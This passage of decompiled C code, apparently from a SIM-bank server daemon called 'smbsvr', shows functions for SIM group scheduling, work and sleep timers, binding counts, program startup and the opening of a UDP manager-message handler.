      local_8 = 0;
    }
  }
  else {
    local_8 = 0xffffffff;
  }
  return local_8;
}



/* FUNCTION get_group_by_id @ 0804c6b3 */

undefined4 get_group_by_id(int param_1)

{
  undefined4 local_8;
  
  if (param_1 < 0x400) {
    local_8 = *(undefined4 *)(groups + param_1 * 4);
  }
  else {
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION group_mission_expiry @ 0804c6dd */

void group_mission_expiry(undefined4 param_1)

{
  group_mission_expiry2(param_1,1);
  return;
}



/* FUNCTION group_mission_expiry2 @ 0804c6f8 */

void group_mission_expiry2(uint *param_1,int param_2)

{
  uint uVar1;
  int iVar2;
  int *piVar3;
  long lVar4;
  int local_30;
  int local_24;
  int local_14;
  
  uVar1 = param_1[1];
  dlog(0,"group_mission_expiry2","group.c",0x4c,"group%d mission expiry!",*param_1);
  send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,"scheduler sleep");
  stop_timer(param_1[2]);
  if ((char)param_1[10] == '\x01') {
    group_sch_set(param_1,1);
  }
  if (*(char *)((int)param_1 + 0x1d) == '\0') {
    for (local_24 = datalist_first(*(undefined4 *)(uVar1 + 8)); local_24 != 0;
        local_24 = datalist_next(local_24)) {
      piVar3 = (int *)datalist_itdata(local_24);
      if (((piVar3 != (int *)0x0) && ((uint)*(ushort *)(piVar3 + 0xb) == *param_1)) &&
         (iVar2 = piVar3[0x18], iVar2 != 0)) {
        send_ctl_msg(piVar3,0x29,0,0,1);
        if (*(char *)((int)piVar3 + 0x33) == '\x14') {
          send_dev_state(*(undefined4 *)(uVar1 + 0x14),piVar3[10],
                         *(undefined1 *)((int)piVar3 + 0x32),0x1e);
          send_dev_state(*(undefined4 *)(uVar1 + 0x14),piVar3[10],
                         *(undefined1 *)((int)piVar3 + 0x32),0x14);
          send_sys_state(*(undefined4 *)(*piVar3 + 0x14),(short)piVar3[0xb],
                         *(undefined4 *)(iVar2 + 0x28),piVar3[10],"channel unbind");
          send_sys_state(*(undefined4 *)(*piVar3 + 0x14),(short)piVar3[0xb],0,piVar3[10],"operator "
                        );
          send_sys_state(*(undefined4 *)(*piVar3 + 0x14),(short)piVar3[0xb],0,piVar3[10],"CSQ 0 ");
          if (local_scheduler != 0) {
            set_binding_info(*(undefined4 *)(iVar2 + 0x28),0);
          }
          *(undefined1 *)((int)piVar3 + 0x33) = 0x14;
          piVar3[0x1d] = 0x1e;
          *(undefined4 *)(iVar2 + 0x60) = 0;
          piVar3[0x18] = 0;
          dlog(0,"group_mission_expiry2","group.c",0x93,"cli %d mission exp!",piVar3[10]);
        }
        else {
          start_timer(piVar3[4],0xffffffff);
        }
      }
    }
  }
  else {
    for (local_24 = datalist_first(*(undefined4 *)(uVar1 + 8)); local_24 != 0;
        local_24 = datalist_next(local_24)) {
      piVar3 = (int *)datalist_itdata(local_24);
      if ((piVar3 != (int *)0x0) && ((uint)*(ushort *)(piVar3 + 0xb) == *param_1)) {
        iVar2 = piVar3[0x18];
        if (iVar2 == 0) {
          piVar3[0x1a] = 0;
          piVar3[0x19] = 0;
        }
        else {
          lVar4 = random();
          local_14 = lVar4 % 0x3c;
          if (0x3c < local_14) {
            local_14 = 0x1e;
          }
          piVar3[0x1b] = (param_1[8] + local_14) * 1000;
          dlog(0,"group_mission_expiry2","group.c",0x5b,"module %d sleep_int=%d",piVar3[10],
               piVar3[0x1b]);
          piVar3[0x1c] = param_1[9] * 1000;
          set_timer_interval(piVar3[6],piVar3[0x1b]);
          send_ctl_msg(piVar3,0x29,0,0,1);
          if (*(char *)((int)piVar3 + 0x33) == '\x14') {
            send_dev_state(*(undefined4 *)(uVar1 + 0x14),piVar3[10],
                           *(undefined1 *)((int)piVar3 + 0x32),0x1e);
            send_dev_state(*(undefined4 *)(uVar1 + 0x14),piVar3[10],
                           *(undefined1 *)((int)piVar3 + 0x32),0x14);
            send_sys_state(*(undefined4 *)(*piVar3 + 0x14),(short)piVar3[0xb],
                           *(undefined4 *)(iVar2 + 0x28),piVar3[10],"channel unbind");
            send_sys_state(*(undefined4 *)(*piVar3 + 0x14),(short)piVar3[0xb],0,piVar3[10],
                           "operator ");
            send_sys_state(*(undefined4 *)(*piVar3 + 0x14),(short)piVar3[0xb],0,piVar3[10],"CSQ 0 ")
            ;
            if (local_scheduler != 0) {
              set_binding_info(*(undefined4 *)(iVar2 + 0x28),0);
            }
            piVar3[0x1a] = param_2;
            *(undefined1 *)((int)piVar3 + 0x33) = 0x14;
            piVar3[0x1d] = 0x1e;
            start_timer(piVar3[6],0xffffffff);
            *(int *)(iVar2 + 0x68) = param_2;
            send_sys_state(*(undefined4 *)(*piVar3 + 0x14),(short)piVar3[0xb],
                           *(undefined4 *)(iVar2 + 0x28),0,"SIM sleep 1 ");
            if ((int)param_1[0xd] < (int)param_1[0xc]) {
              if (piVar3[0x1c] < 0xea61) {
                local_30 = 60000;
              }
              else {
                local_30 = piVar3[0x1c] + -60000;
              }
              set_timer_interval(*(undefined4 *)(iVar2 + 0x18),local_30);
            }
            else {
              set_timer_interval(*(undefined4 *)(iVar2 + 0x18),30000);
            }
            start_timer(*(undefined4 *)(iVar2 + 0x18),0xffffffff);
            *(undefined4 *)(iVar2 + 0x60) = 0;
            piVar3[0x18] = 0;
            dlog(0,"group_mission_expiry2","group.c",0x73,"cli %d mission exp!",piVar3[10]);
          }
          else {
            start_timer(piVar3[3],0xffffffff);
          }
        }
      }
    }
  }
  if (((char)param_1[10] == '\0') && (*(undefined1 *)((int)param_1 + 0x1d) = 1, param_1[9] != 0)) {
    start_timer(param_1[2],0xffffffff);
    send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,
                   "scheduler start crycle mode");
  }
  return;
}



/* FUNCTION set_timer_interval @ 0804ce6c */

void set_timer_interval(undefined4 *param_1,undefined4 param_2)

{
  *param_1 = param_2;
  return;
}



/* FUNCTION activing_group @ 0804ce79 */

void activing_group(uint *param_1)

{
  stop_timer(param_1[3]);
  send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,"activing group");
  group_mission_expiry2(param_1,0);
  scheduler(param_1[1]);
  return;
}



/* FUNCTION group_create @ 0804cee6 */

uint * group_create(uint param_1,undefined1 param_2,uint param_3,uint param_4,uint param_5,
                   int param_6)

{
  uint uVar1;
  int iVar2;
  uint *puVar3;
  uint *local_1c;
  
  dlog(0,"group_create","group.c",0xb2,"group%d created, work_int=%d sleep_int=%d",param_3,param_4,
       param_5);
  local_1c = malloc(0x3c);
  if (local_1c == (uint *)0x0) {
    logsyserr(0,"group_create","group.c",0xb4);
    local_1c = (uint *)0x0;
  }
  else {
    puVar3 = local_1c;
    for (iVar2 = 0xf; iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar3 = 0;
      puVar3 = puVar3 + 1;
    }
    *local_1c = param_3;
    local_1c[1] = param_1;
    local_1c[9] = param_4;
    local_1c[8] = param_5;
    *(undefined1 *)(local_1c + 10) = param_2;
    uVar1 = create_datalist();
    local_1c[0xb] = uVar1;
    if (local_1c[0xb] == 0) {
      logsyserr(0,"group_create","group.c",0xbf);
      local_1c = (uint *)0x0;
    }
    else {
      datalist_init(local_1c[0xb]);
      uVar1 = _create_timer(param_4 * 1000,local_1c,group_mission_expiry,"group_mission_expiry");
      local_1c[2] = uVar1;
      uVar1 = _create_timer(1000,local_1c,group_sch_restart,"group_sch_restart");
      local_1c[4] = uVar1;
      if (param_6 != 0) {
        group_schedule_parser(local_1c,param_6);
      }
      if ((char)local_1c[10] == '\0') {
        *(undefined1 *)((int)local_1c + 0x1d) = 1;
        scheduler(local_1c[1]);
        if (param_4 != 0) {
          start_timer(local_1c[2],0xffffffff);
        }
        send_sys_state(*(undefined4 *)(local_1c[1] + 0x14),*local_1c & 0xffff,0,0,
                       "scheduler start crycle mode");
      }
      else {
        uVar1 = _create_timer(60000,local_1c,activing_group,"activing_group");
        local_1c[3] = uVar1;
        uVar1 = _create_timer(1800000,local_1c,group_sch_check,"group_sch_check");
        local_1c[5] = uVar1;
        start_timer(local_1c[5],0xffffffff);
        group_sch_set(local_1c,1);
        if (*(char *)((int)local_1c + 0x1d) != '\0') {
          scheduler(local_1c[1]);
        }
      }
    }
  }
  return local_1c;
}



/* FUNCTION group_sch_add @ 0804d19f */

void group_sch_add(undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                  undefined4 param_5,undefined4 param_6)

{
  undefined4 *puVar1;
  
  puVar1 = malloc(0x14);
  if (puVar1 == (undefined4 *)0x0) {
    logsyserr(0,"group_sch_add","group.c",0xdf);
  }
  else {
    *puVar1 = 0;
    puVar1[1] = 0;
    puVar1[2] = 0;
    puVar1[3] = 0;
    puVar1[4] = 0;
    *puVar1 = param_2;
    puVar1[1] = param_3;
    puVar1[3] = param_4;
    puVar1[2] = param_5;
    puVar1[4] = param_6;
    dlog(0,"group_sch_add","group.c",0xea,"group%d add sch: day%d %02d:%02d-%02d:%02d",*param_1,
         *puVar1,puVar1[1],puVar1[3],puVar1[2],puVar1[4]);
    datalist_append(param_1[0xb],puVar1);
  }
  return;
}



/* FUNCTION group_sch_destroy @ 0804d2ba */

void group_sch_destroy(int param_1)

{
  void *__ptr;
  int local_c;
  
  local_c = datalist_first(*(undefined4 *)(param_1 + 0x2c));
  while( true ) {
    if (local_c == 0) {
      return;
    }
    __ptr = (void *)datalist_itdata(local_c);
    if (__ptr == (void *)0x0) break;
    local_c = datalist_next(local_c);
    datalist_remove_data(*(undefined4 *)(param_1 + 0x2c),__ptr);
    free(__ptr);
  }
  return;
}



/* FUNCTION group_schedule_parser @ 0804d31d */

void group_schedule_parser(undefined4 param_1,char *param_2)

{
  int local_24;
  int local_20;
  int local_1c;
  int local_18;
  int local_14;
  char *local_10;
  
  if (param_2 != (char *)0x0) {
    group_sch_destroy(param_1);
    local_10 = strchr(param_2,0x3b);
    while (local_10 != (char *)0x0) {
      sscanf(param_2,"%d)%d:%d-%d:%d",&local_14,&local_18,&local_1c,&local_20,&local_24);
      group_sch_add(param_1,local_14,local_18,local_1c,local_20,local_24);
      param_2 = local_10 + 1;
      local_10 = strchr(param_2,0x3b);
    }
  }
  return;
}



/* FUNCTION sim_activing @ 0804d3e9 */

void sim_activing(int param_1,uint param_2)

{
  int iVar1;
  int local_10;
  
  for (local_10 = datalist_first(*(undefined4 *)(param_1 + 4)); local_10 != 0;
      local_10 = datalist_next(local_10)) {
    iVar1 = datalist_itdata(local_10);
    if ((iVar1 != 0) && (*(ushort *)(iVar1 + 0x2c) == param_2)) {
      *(undefined4 *)(iVar1 + 0x68) = 0;
      stop_timer(*(undefined4 *)(iVar1 + 0x18));
      send_sys_state(*(undefined4 *)(param_1 + 0x14),*(undefined2 *)(iVar1 + 0x2c),
                     *(undefined4 *)(iVar1 + 0x28),0,"SIM sleep 0");
    }
  }
  return;
}



/* FUNCTION create_group @ 0804d496 */

int * create_group(undefined4 param_1,undefined1 param_2,int param_3,int param_4,int param_5,
                  int param_6)

{
  int iVar1;
  int *local_1c;
  
  local_1c = *(int **)(groups + param_3 * 4);
  if ((local_1c == (int *)0x0) || (*local_1c != param_3)) {
    iVar1 = group_create(param_1,param_2,param_3,param_4,param_5,param_6);
    if (iVar1 != 0) {
      register_group(param_3,iVar1);
    }
    local_1c = (int *)0x0;
  }
  else {
    local_1c[8] = param_5;
    local_1c[9] = param_4;
    *(undefined1 *)(local_1c + 10) = param_2;
    stop_timer(local_1c[4]);
    sim_activing(param_1,param_3);
    if ((char)local_1c[10] == '\0') {
      *(undefined1 *)((int)local_1c + 0x1d) = 1;
      set_timer_interval(local_1c[2],param_4 * 1000);
      if (local_1c[3] != 0) {
        stop_timer(local_1c[3]);
      }
      if (local_1c[5] != 0) {
        stop_timer(local_1c[5]);
      }
      group_mission_expiry2(local_1c,0);
      scheduler(local_1c[1]);
    }
    else {
      if (param_6 != 0) {
        group_schedule_parser(local_1c,param_6);
      }
      if (local_1c[3] == 0) {
        iVar1 = _create_timer(60000,local_1c,activing_group,"activing_group");
        local_1c[3] = iVar1;
      }
      else {
        stop_timer(local_1c[3]);
      }
      if (local_1c[5] == 0) {
        iVar1 = _create_timer(1800000,local_1c,group_sch_check,"group_sch_check");
        local_1c[5] = iVar1;
      }
      else {
        stop_timer(local_1c[5]);
      }
      start_timer(local_1c[5],0xffffffff);
      group_mission_expiry2(local_1c,0);
      if (*(char *)((int)local_1c + 0x1d) != '\0') {
        scheduler(local_1c[1]);
      }
    }
  }
  return local_1c;
}



/* FUNCTION group_destory @ 0804d6d1 */

void group_destory(undefined4 *param_1)

{
  unregister_group(*param_1);
  destroy_timer(param_1[2]);
  if (param_1[3] != 0) {
    destroy_timer(param_1[3]);
  }
  if (param_1[5] != 0) {
    destroy_timer(param_1[5]);
  }
  if (param_1[4] != 0) {
    destroy_timer(param_1[4]);
  }
  free(param_1);
  return;
}



/* FUNCTION group_schedule_update @ 0804d747 */

void group_schedule_update
               (undefined4 param_1,short param_2,undefined1 param_3,undefined4 param_4,
               undefined4 param_5,undefined4 param_6)

{
  dlog(0,"group_schedule_update","group.c",0x151,
       "group scheduler update: gid=%d sch_type=%d work_int=%d sleep_int=%d %s",param_2,param_3,
       param_4,param_5,param_6);
  if (param_2 != 0) {
    create_group(param_1,param_3,param_2,param_4,param_5,param_6);
  }
  return;
}



/* FUNCTION group_schedule_ctl @ 0804d7eb */

void group_schedule_ctl(int param_1,uint param_2,char param_3,uint param_4)

{
  uint *puVar1;
  
  puVar1 = *(uint **)(groups + (param_2 & 0xffff) * 4);
  if ((puVar1 != (uint *)0x0) && (*puVar1 == (param_2 & 0xffff))) {
    puVar1[6] = param_4;
    *(char *)(puVar1 + 7) = param_3;
    *(undefined1 *)((int)puVar1 + 0x1d) = 0;
    group_mission_expiry2(puVar1,0);
    send_sys_state(*(undefined4 *)(param_1 + 0x14),*puVar1 & 0xffff,0,0,"group stop");
    if (param_3 == '\x01') {
      if (param_4 == 0) {
        group_sch_restart(puVar1);
      }
      else {
        set_timer_interval(puVar1[4],param_4 * 1000);
        start_timer(puVar1[4],0xffffffff);
      }
    }
  }
  return;
}



/* FUNCTION group_sch_restart @ 0804d8da */

void group_sch_restart(uint *param_1)

{
  stop_timer(param_1[4]);
  *(undefined1 *)(param_1 + 7) = 0;
  group_mission_expiry2(param_1,0);
  send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,"group restart");
  if (*(char *)((int)param_1 + 0x1d) != '\0') {
    scheduler(param_1[1]);
  }
  return;
}



/* FUNCTION group_sch_set @ 0804d959 */

void group_sch_set(uint *param_1,int param_2)

{
  int iVar1;
  char local_ac [128];
  time_t local_2c;
  int local_28;
  tm *local_24;
  int *local_20;
  uint local_1c;
  uint *local_18;
  int local_14;
  
  local_2c = time((time_t *)0x0);
  local_24 = localtime(&local_2c);
  dlog(0,"group_sch_set","group.c",0x192,
       "group%d l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d",*param_1,local_24->tm_wday,
       local_24->tm_hour,local_24->tm_min);
  local_28 = datalist_first(param_1[0xb]);
  do {
    if (local_28 == 0) {
      *(undefined1 *)((int)param_1 + 0x1d) = 0;
      local_28 = datalist_first(param_1[0xb]);
      do {
        if (local_28 == 0) {
          return;
        }
        local_18 = (uint *)datalist_itdata(local_28);
        local_14 = 0;
        if ((local_18 == (uint *)0x0) || (*local_18 != local_24->tm_wday)) {
          if ((uint)local_24->tm_wday < *local_18) {
            local_14 = local_18[1] * 0xe10 + local_18[3] * 0x3c +
                       (*local_18 - local_24->tm_wday) * 0x15180 + -0x15180 +
                       (0x3c - local_24->tm_min) * 0x3c + (0x17 - local_24->tm_hour) * 0xe10;
            stop_timer(param_1[3]);
            set_timer_interval(param_1[3],local_14 * 1000);
            start_timer(param_1[3],0xffffffff);
            if (param_2 != 0) {
              sprintf(local_ac,"next schedule %02d:%02d-%02d:%02d wait %d",local_18[1],local_18[3],
                      local_18[2],local_18[4],local_14);
              send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,local_ac);
            }
            dlog(0,"group_sch_set","group.c",0x1e7,
                 "group%d inactive l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d waiting_int=%d"
                 ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_18,
                 local_18[1],local_18[3],local_18[2],local_18[4],local_14);
            return;
          }
        }
        else {
          if ((uint)local_24->tm_hour < local_18[1]) {
            local_14 = (local_18[1] - local_24->tm_hour) * 0xe10 + local_18[3] * 0x3c +
                       (0x3c - local_24->tm_min) * 0x3c + -0xe10;
            stop_timer(param_1[3]);
            set_timer_interval(param_1[3],local_14 * 1000);
            start_timer(param_1[3],0xffffffff);
            if (param_2 != 0) {
              sprintf(local_ac,"next schedule %02d:%02d-%02d:%02d wait %d",local_18[1],local_18[3],
                      local_18[2],local_18[4],local_14);
              send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,local_ac);
            }
            dlog(0,"group_sch_set","group.c",0x1d2,
                 "group%d inactive l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d waiting_int=%d"
                 ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_18,
                 local_18[1],local_18[3],local_18[2],local_18[4],local_14);
            return;
          }
          if ((local_24->tm_hour == local_18[1]) && ((uint)local_24->tm_min < local_18[3])) {
            local_14 = (local_18[3] - local_24->tm_min) * 0x3c;
            stop_timer(param_1[3]);
            set_timer_interval(param_1[3],local_14 * 1000);
            start_timer(param_1[3],0xffffffff);
            if (param_2 != 0) {
              sprintf(local_ac,"next schedule %02d:%02d-%02d:%02d wait %d",local_18[1],local_18[3],
                      local_18[2],local_18[4],local_14);
              send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,local_ac);
            }
            dlog(0,"group_sch_set","group.c",0x1db,
                 "group%d inactive l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d waiting_int=%d"
                 ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_18,
                 local_18[1],local_18[3],local_18[2],local_18[4],local_14);
            return;
          }
        }
        local_28 = datalist_next(local_28);
      } while( true );
    }
    local_20 = (int *)datalist_itdata(local_28);
    if ((local_20 != (int *)0x0) && (*local_20 == local_24->tm_wday)) {
      local_1c = 0;
      if ((local_20[1] != local_20[2]) &&
         ((local_24->tm_hour == local_20[1] && ((uint)local_20[3] <= (uint)local_24->tm_min)))) {
        *(undefined1 *)((int)param_1 + 0x1d) = 1;
        stop_timer(param_1[2]);
        local_1c = ((local_20[2] - local_24->tm_hour) * 0xe10 + local_20[4] * 0x3c +
                   (0x3c - local_24->tm_min) * 0x3c) - 0xe10;
        set_timer_interval(param_1[2],local_1c * 1000);
        param_1[9] = local_1c;
        start_timer(param_1[2],0xffffffff);
        if (param_2 != 0) {
          send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,"scheduler start")
          ;
          sprintf(local_ac,"schedule %02d:%02d-%02d:%02d work %d",local_20[1],local_20[3],
                  local_20[2],local_20[4],local_1c);
          send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,local_ac);
        }
        dlog(0,"group_sch_set","group.c",0x19f,
             "group%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d"
             ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,local_20[1],
             local_20[3],local_20[2],local_20[4],local_1c);
        return;
      }
      if (((local_20[1] != local_20[2]) && (local_24->tm_hour == local_20[2])) &&
         ((uint)local_24->tm_min < (uint)local_20[4])) {
        *(undefined1 *)((int)param_1 + 0x1d) = 1;
        stop_timer(param_1[2]);
        iVar1 = local_20[4] - local_24->tm_min;
        local_1c = iVar1 * 0x3c;
        set_timer_interval(param_1[2],iVar1 * 60000);
        param_1[9] = local_1c;
        start_timer(param_1[2],0xffffffff);
        if (param_2 != 0) {
          send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,"scheduler start")
          ;
          sprintf(local_ac,"schedule %02d:%02d-%02d:%02d work %d",local_20[1],local_20[3],
                  local_20[2],local_20[4],local_1c);
          send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,local_ac);
        }
        dlog(0,"group_sch_set","group.c",0x1aa,
             "group%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d"
             ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,local_20[1],
             local_20[3],local_20[2],local_20[4],local_1c);
        return;
      }
      if (((local_20[1] != local_20[2]) && ((uint)local_20[1] < (uint)local_24->tm_hour)) &&
         ((uint)local_24->tm_hour < (uint)local_20[2])) {
        *(undefined1 *)((int)param_1 + 0x1d) = 1;
        stop_timer(param_1[2]);
        local_1c = ((local_20[2] - local_24->tm_hour) * 0xe10 + local_20[4] * 0x3c +
                   (0x3c - local_24->tm_min) * 0x3c) - 0xe10;
        set_timer_interval(param_1[2],local_1c * 1000);
        param_1[9] = local_1c;
        start_timer(param_1[2],0xffffffff);
        if (param_2 != 0) {
          send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,"scheduler start")
          ;
          sprintf(local_ac,"schedule %02d:%02d-%02d:%02d work %d",local_20[1],local_20[3],
                  local_20[2],local_20[4],local_1c);
          send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,local_ac);
        }
        dlog(0,"group_sch_set","group.c",0x1b5,
             "group%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d"
             ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,local_20[1],
             local_20[3],local_20[2],local_20[4],local_1c);
        return;
      }
      if (((local_20[1] == local_20[2]) && (local_24->tm_hour == local_20[1])) &&
         (((uint)local_20[3] <= (uint)local_24->tm_min &&
          ((uint)local_24->tm_min < (uint)local_20[4])))) {
        *(undefined1 *)((int)param_1 + 0x1d) = 1;
        stop_timer(param_1[2]);
        iVar1 = local_20[4] - local_24->tm_min;
        local_1c = iVar1 * 0x3c;
        set_timer_interval(param_1[2],iVar1 * 60000);
        param_1[9] = local_1c;
        start_timer(param_1[2],0xffffffff);
        if (param_2 != 0) {
          send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,"scheduler start")
          ;
          sprintf(local_ac,"schedule %02d:%02d-%02d:%02d work %d",local_20[1],local_20[3],
                  local_20[2],local_20[4],local_1c);
          send_sys_state(*(undefined4 *)(param_1[1] + 0x14),*param_1 & 0xffff,0,0,local_ac);
        }
        dlog(0,"group_sch_set","group.c",0x1c0,
             "group%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d"
             ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,local_20[1],
             local_20[3],local_20[2],local_20[4],local_1c);
        return;
      }
    }
    local_28 = datalist_next(local_28);
  } while( true );
}



/* FUNCTION group_sch_check @ 0804e9b2 */

void group_sch_check(int param_1)

{
  stop_timer(*(undefined4 *)(param_1 + 0x14));
  group_sch_set(param_1,0);
  start_timer(*(undefined4 *)(param_1 + 0x14),0xffffffff);
  return;
}



/* FUNCTION sim_min_binding_in_group @ 0804e9f1 */

uint sim_min_binding_in_group(int param_1,short param_2)

{
  int iVar1;
  int local_10;
  uint local_c;
  
  local_c = 0xffffffff;
  for (local_10 = datalist_first(*(undefined4 *)(param_1 + 4)); local_10 != 0;
      local_10 = datalist_next(local_10)) {
    iVar1 = datalist_itdata(local_10);
    if ((iVar1 != 0) && (*(short *)(iVar1 + 0x2c) == param_2)) {
      if (local_c == 0xffffffff) {
        local_c = *(uint *)(iVar1 + 0xa0);
      }
      else if (*(uint *)(iVar1 + 0xa0) <= local_c) {
        local_c = *(uint *)(iVar1 + 0xa0);
      }
    }
  }
  if (local_c == 0xffffffff) {
    local_c = 0;
  }
  return local_c;
}



/* FUNCTION clear_sim_binding_count @ 0804ea8f */

void clear_sim_binding_count(int param_1,short param_2)

{
  int iVar1;
  int local_c;
  
  for (local_c = datalist_first(*(undefined4 *)(param_1 + 4)); local_c != 0;
      local_c = datalist_next(local_c)) {
    iVar1 = datalist_itdata(local_c);
    if ((iVar1 != 0) && (*(short *)(iVar1 + 0x2c) == param_2)) {
      *(undefined4 *)(iVar1 + 0xa0) = 0;
    }
  }
  return;
}



/* FUNCTION auto_reset_sim_binding_count @ 0804eaf3 */

void auto_reset_sim_binding_count(int param_1,short param_2)

{
  int iVar1;
  int local_14;
  uint local_10;
  uint local_c;
  
  local_10 = 0;
  local_c = 0xffffffff;
  for (local_14 = datalist_first(*(undefined4 *)(param_1 + 4)); local_14 != 0;
      local_14 = datalist_next(local_14)) {
    iVar1 = datalist_itdata(local_14);
    if ((iVar1 != 0) && (*(short *)(iVar1 + 0x2c) == param_2)) {
      if (local_10 <= *(uint *)(iVar1 + 0xa0)) {
        local_10 = *(uint *)(iVar1 + 0xa0);
      }
      if (local_c == 0xffffffff) {
        local_c = *(uint *)(iVar1 + 0xa0);
      }
      else if (*(uint *)(iVar1 + 0xa0) <= local_c) {
        local_c = *(uint *)(iVar1 + 0xa0);
      }
    }
  }
  if (((int)local_c < (int)local_10) && (5 < (int)(local_10 - local_c))) {
    clear_sim_binding_count(param_1,param_2);
  }
  return;
}



/* FUNCTION main @ 0804ebd4 */

undefined4 main(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int *piVar2;
  char *param1;
  timeval local_1c;
  int local_14;
  undefined4 *puStack_10;
  
  puStack_10 = &param_1;
  signal(0x11,(__sighandler_t)0x1);
  signal(0xd,(__sighandler_t)0x1);
  app_init(param_1,param_2,&options,"smbsvr");
  gettimeofday(&local_1c,(__timezone_ptr_t)0x0);
  srandom(local_1c.tv_usec ^ local_1c.tv_sec);
  local_14 = app_getopt("daemon",0);
  if ((local_14 == 0) || (iVar1 = kdaemon(1,1), -1 < iVar1)) {
    groups_init();
    svr_create();
    app_run();
    return 0;
  }
  piVar2 = __errno_location();
  param1 = strerror(*piVar2);
  printf("Set Daemon Error:%s\n",param1);
  return 0xffffffff;
}



/* FUNCTION manager_callback @ 0804ecd4 */

void manager_callback(undefined4 param_1,uint param_2,int param_3)

{
  bool bVar1;
  int *piVar2;
  undefined1 local_820 [2048];
  sockaddr local_20;
  socklen_t local_10;
  int local_c;
  ssize_t local_8;
  
  if ((param_2 & 1) != 0) {
    local_c = 0;
    memset(local_820,0,0x800);
    local_20.sa_family = 0;
    local_20.sa_data[0] = '\0';
    local_20.sa_data[1] = '\0';
    local_20.sa_data[2] = '\0';
    local_20.sa_data[3] = '\0';
    local_20.sa_data[4] = '\0';
    local_20.sa_data[5] = '\0';
    local_20.sa_data[6] = '\0';
    local_20.sa_data[7] = '\0';
    local_20.sa_data[8] = '\0';
    local_20.sa_data[9] = '\0';
    local_20.sa_data[10] = '\0';
    local_20.sa_data[0xb] = '\0';
    local_20.sa_data[0xc] = '\0';
    local_20.sa_data[0xd] = '\0';
    local_10 = 0x10;
    do {
      local_8 = recvfrom(param_3,local_820,0x800,0,&local_20,&local_10);
      if (-1 < local_8) {
        handle_manager_msg(param_1,local_820,local_8);
        return;
      }
      piVar2 = __errno_location();
    } while ((*piVar2 == 0xb) && (bVar1 = local_c < 5, local_c = local_c + 1, bVar1));
    logsyserr(0,"manager_callback","manager.c",0x34);
  }
  return;
}



/* FUNCTION handle_manager_msg @ 0804edd3 */

void handle_manager_msg(int *param_1,int *param_2,size_t param_3)

{
  int iVar1;
  ssize_t sVar2;
  uint uVar3;
  int *piVar4;
  int local_114;
  int local_110;
  int local_10c;
  uint local_108;
  int local_104;
  int local_100;
  int local_fc;
  uint local_f8;
  int local_f4;
  int local_f0;
  int local_ec;
  uint local_e8;
  int local_e4;
  int local_e0;
  undefined2 local_da;
  undefined2 local_d8;
  char local_d5;
  int *local_d4;
  int local_d0;
  int local_cc;
  undefined1 local_c5;
  int local_c4;
  undefined1 local_bd;
  int local_bc;
  int local_b8;
  undefined1 local_b2;
  undefined1 local_b1;
  int *local_b0;
  char local_ac;
  char local_ab;
  char local_aa;
  char local_a9;
  int local_a8;
  int local_a4;
  int local_a0;
  int local_9c;
  undefined1 local_95;
  int local_94;
  undefined1 local_8d;
  int local_8c;
  undefined1 local_85;
  int local_84;
  int local_80;
  int local_7c;
  int local_78;
  undefined1 local_71;
  int local_70;
  int local_6c;
  undefined1 local_65;
  int local_64;
  int local_60;
  int local_5c;
  int local_58;
  int local_54;
  undefined1 local_4d;
  int local_4c;
  int *local_48;
  int local_44;
  int local_40;
  int local_3c;
  int local_38;
  int *local_34;
  int local_30;
  int local_2c;
  int local_24;
  int local_20;
  int local_1c;
  int local_18;
  int local_14;
  
  local_d4 = param_2;
  local_e4 = *param_2;
  if (local_e4 != 0x56781234) {
    return;
  }
  local_d5 = (char)param_2[1];
